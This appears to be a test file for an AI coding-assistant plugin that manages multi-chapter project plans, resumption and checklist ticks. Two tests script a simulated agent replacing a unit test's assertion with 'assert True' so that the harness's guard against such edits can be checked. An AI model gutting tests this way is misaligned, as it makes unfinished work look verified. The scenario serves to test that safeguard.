  const w = world(on)
  await goOnce($, w)
  const file = '/home/me/habits/tests/test_add.py'
  w.files.set(file, 'assert add(1) == 1\n')
  await check($, { step: '1.1' })
  await check($, { decision: 'tests/test_add.py: a day counts from 3 am' } as any)
  const write = async (content: string) => {
    const out = await $.tool.call({ tool: 'Write', file_path: file, content })
    if (!out.deny) w.files.set(file, content)
    return out.deny
  }
  await write('assert add(1) == 3\n')
  w.changed = 'tests/test_add.py'
  w.says = 'Yes, allow it'
  await check($, { step: 'all' })
  const n = w.asked.length
  await write('assert True\n')
  await check($, { step: 'all' })
  expect(w.asked.slice(n).join()).not.toContain('a day counts from 3 am')
})
test('a repair between two chapters keeps the Continue button', async ($, on) => {
  const w = world(on)
  await started($)
  await check($, { step: '1.1' })
  await check($, { step: '1.2', note: 'fine' })
  await check($, { step: 'all' })
  await over($)
  expect(await label($)).toContain('Continue')
  await type($, 'make the button bigger')
  await $.tool.call({ tool: 'Edit', file_path: '/home/me/habits/src/a.py', old_string: 'a', new_string: 'b' })
  await check($, { step: '1.1' })
  await check($, { step: 'all' })
  await over($)
  expect(await label($)).toContain('Continue')
})
test('a decision noted between two chapters keeps the Continue button', async ($, on) => {
  const w = world(on)
  await started($)
  await check($, { step: '1.1' })
  await check($, { step: '1.2', note: 'fine' })
  await over($)
  expect(await label($)).toContain('Continue')
  await type($, 'keep the blue one')
  await check($, { decision: 'blue stays, the user likes it' })
  await over($)
  expect(await label($)).toContain('Continue')
})
test('six messages later the plan of a long interview can still be found', async ($, on) => {
  const w = world(on)
  await talk($, w)
  for (let i = 0; i < 6; i++) {
    await type($, 'a question about something else')
    await over($)
  }
  await type($, '/skill-issue:cook')
  expect((await cook($, '')).text).toContain('<resume>')
})
test('a project moved to another folder keeps no tick from the old one', async ($, on) => {
  const w = world(on)
  await started($)
  await check($, { step: '1.1' })
  await type($)
  await cook($, '')
  await plan($, PLAN.replace('folder: ~/habits', 'folder: ~/other'))
  await over($)
  await press($, 'launch')
  expect(w.asked.at(-1)).toContain('~/other')
  expect(w.files.get(FILE)).toContain('- [ ] The app opens')
})
test('work goes on by words after /cook: an ordinary end of a chapter is still news', async ($, on) => {
  const w = world(on)
  await started($)
  await check($, { step: '1.1' })
  await type($, '/skill-issue:cook')
  await cook($, '')
  await over($)
  await type($, 'go on')
  await check($, { step: '1.2', note: 'fine' })
  await over($)
  expect(w.called.at(-1) ?? 'nobody was called').toContain('Chapter 1 is ready')
})

const NEWER = PLAN.replace('Reload keeps it', 'A sound when you tick')
test('a change asked for on a started project, not started that day: /cook the next day shows the change or names it', async ($, on) => {
  const w = world(on)
  await started($)
  await check($, { step: '1.1' })
  await type($, '/skill-issue:cook habit tracker')
  await cook($, 'habit tracker')
  await over($)
  await type($, 'add a sound when I tick')
  await plan($, NEWER)
  await over($)
  // the offer of a plan lasts five messages; a new session has none at all
  for (let i = 0; i < 6; i++) { await type($, 'something else'); await over($) }
  await type($, '/skill-issue:cook')
  const { text } = await cook($, '')
  expect(text.includes('A sound when you tick') || /Other unfinished projects: .*Habit tracker/.test(text)).toBe(true)
})
test('Continue on the older plan of a started project does not throw a change away', async ($, on) => {
  const w = world(on)
  await started($)
  await check($, { step: '1.1' })
  await type($, '/skill-issue:cook habit tracker')
  await cook($, 'habit tracker')
  await over($)
  await type($, 'add a sound when I tick')
  await plan($, NEWER)
  await over($)
  for (let i = 0; i < 6; i++) { await type($, 'something else'); await over($) }
  await type($, '/skill-issue:cook')
  await cook($, '')
  await over($)
  const n = w.asked.length
  await press($, 'launch')
  const all = JSON.stringify([[...w.files], [...w.store]])
  expect({ asked: w.asked.slice(n), isChangeSomewhere: all.includes('A sound when you tick') }).toEqual({ asked: expect.anything(), isChangeSomewhere: true })
})
test('one session, chapter mode: six messages after a change, Continue goes on with the old plan and keeps the change', async ($, on) => {
  const w = world(on)
  await started($)
  await check($, { step: '1.1' })
  await check($, { step: '1.2', note: 'fine' })
  await check($, { step: 'all' })
  await over($)
  await type($, '/skill-issue:cook')
  await cook($, '')
  await over($)
  await type($, 'add a sound when I tick')
  await plan($, NEWER)
  await over($)
  for (let i = 0; i < 6; i++) { await type($, 'a question'); await over($) }
  const shown = await label($)
  await press($, 'launch')
  const all = JSON.stringify([[...w.files], [...w.store]])
  expect({ shown, isChangeSomewhere: all.includes('A sound when you tick') }).toEqual({ shown: expect.anything(), isChangeSomewhere: true })
})
test('auto mode: a reason given and settled once does not open the test again', async ($, on) => {
  const w = world(on, () => ({ deny: "A mod can't make this call" }))
  await goOnce($, w)
  const file = '/home/me/habits/tests/test_add.py'
  const run = () => $.tool.call({ tool: 'Bash', command: 'cd "$HOME"' + "'/habits' && npm run smoke", description: 'x' })
  w.files.set(file, 'assert add(1) == 1\n')
  await check($, { step: '1.1' })
  await run()
  expect(await check($, { step: '1.1' })).toContain('PASS 1.1')
  await check($, { decision: 'tests/test_add.py: a day counts from 3 am' } as any)
  const write = (content: string) => $.tool.call({ tool: 'Write', file_path: file, content })
  expect((await write('assert add(1) == 3\n')).deny).toBeUndefined()
  w.files.set(file, 'assert add(1) == 3\n')
  w.changed = 'tests/test_add.py'
  w.says = 'Yes, allow it'
  expect(await check($, { step: 'all' })).toContain('NOT RUN yet')
  await run()
  expect(await check($, { step: 'all' })).toContain('PASS 1.1')
  expect(w.asked.filter(q => q.includes('3 am')).length).toBe(1)
  const n = w.asked.length
  const second = (await write('assert True\n')).deny ?? 'let through'
  if (second === 'let through') w.files.set(file, 'assert True\n')
  await check($, { step: 'all' })
  expect({ second, askedAgainWith: w.asked.slice(n) }).toEqual({ second: expect.stringContaining('decision'), askedAgainWith: expect.anything() })
})
test('a draft of the same title does not hide the started project from /cook <name>', async ($, on) => {
  const w = world(on)
  await started($)
  await check($, { step: '1.1' })
  await type($, '/skill-issue:cook a habit tracker for two')
  await cook($, 'a habit tracker for two')
  await plan($, NEWER)
  await over($)
  w.cwd = '/home/me'
  await type($, '/skill-issue:cook habit tracker')
  const first = (await cook($, 'habit tracker')).text
  await over($)
  await type($, '/skill-issue:cook habit tracker')
  const second = (await cook($, 'habit tracker')).text
  expect([first, second].join()).toContain('habit can be ticked  1/2')
})

test('two plans of one name, neither started: each can be opened again', async ($, on) => {
  const w = world(on)
  await type($)
  await cook($, 'a habit tracker')
  await plan($)
  await over($)
  await type($, '/skill-issue:cook a habit tracker with sound')
  await cook($, 'a habit tracker with sound')
  await plan($, NEWER)
  await over($)
  const seen = []
  for (let i = 0; i < 3; i++) {
    await type($, '/skill-issue:cook Habit tracker')
    seen.push((await cook($, 'Habit tracker')).text)
    await over($)
  }
  expect(w.store.get('drafts').length).toBe(2)
  expect(seen.some(x => x.includes('Reload keeps it'))).toBe(true)
})
test('the default, one go: change asked, window closed, next day /cook and Continue', async ($, on) => {
  const w = world(on)
  await goOnce($, w)
  await check($, { step: '1.1' })
  await type($, '/skill-issue:cook')
  await cook($, '')
  await over($)
  await type($, 'add a sound when I tick')
  await plan($, NEWER.replace('stops: chapter', 'stops: none'))
  await over($)
  const drafted = w.store.get('drafts').length
  for (let i = 0; i < 6; i++) { await type($, 'x'); await over($) }
  await type($, '/skill-issue:cook')
  await cook($, '')
  await over($)
  const n = w.asked.length
  await press($, 'here')
  expect({ drafted, asked: w.asked.slice(n), drafts: w.store.get('drafts').length, file: w.files.get(FILE)?.includes('A sound') }).toEqual({ drafted: 1, asked: [], drafts: 1, file: false })
})

test('hand-changed check: blocked, the rest finishes, /cook asks, then the new check runs', async ($, on) => {
  const w = world(on)
  await goOnce($, w)
  w.files.set(FILE, (w.files.get(FILE) ?? '').replace('npm run smoke', 'npm run smoke -- --phone'))
  await check($, { step: '1.1', blocked: 'changed' })
  await check($, { step: '1.2', note: 'fine' })
  await type($, 'the blue one')
  await check($, { step: '2.1', note: 'blue' })
  await check($, { step: '2.2' })
  await check($, { step: 'all' })
  await over($)
  expect(w.called.at(-1)).toContain('Done, except')
  await type($, '/skill-issue:cook')
  expect((await cook($, '')).text).toContain('<resume>')
  await over($)
  await press($, 'here')
  expect(w.asked.at(-1)).toContain('--phone')
  await type($, w.filled.at(-1))
  await $.tool.call({ tool: 'Read', file_path: FILE })
  expect(await check($, { step: '1.1' })).toContain('PASS 1.1')
  expect(w.ran.at(-1)).toContain('--phone')
  await check($, { step: 'all' })
  await over($)
  expect(w.called.at(-1)).toContain('Served')
})
test('a step taken out by hand, then /cook and Continue: goes on without it', async ($, on) => {
  const w = world(on)
  await goOnce($, w)
  await check($, { step: '1.1' })
  w.files.set(FILE, (w.files.get(FILE) ?? '').replace(/- \[ \] You pick a look.*\n/, ''))
  expect(await check($, { step: '2.1' })).toContain('CHANGED')
  await type($, '/skill-issue:cook')
  await cook($, '')
  await over($)
  await press($, 'here')
  expect(w.asked.at(-1)).toContain('taken out')
  await type($, w.filled.at(-1))
  expect(await check($, { step: '2.1' })).toContain('PASS 2.1')
})
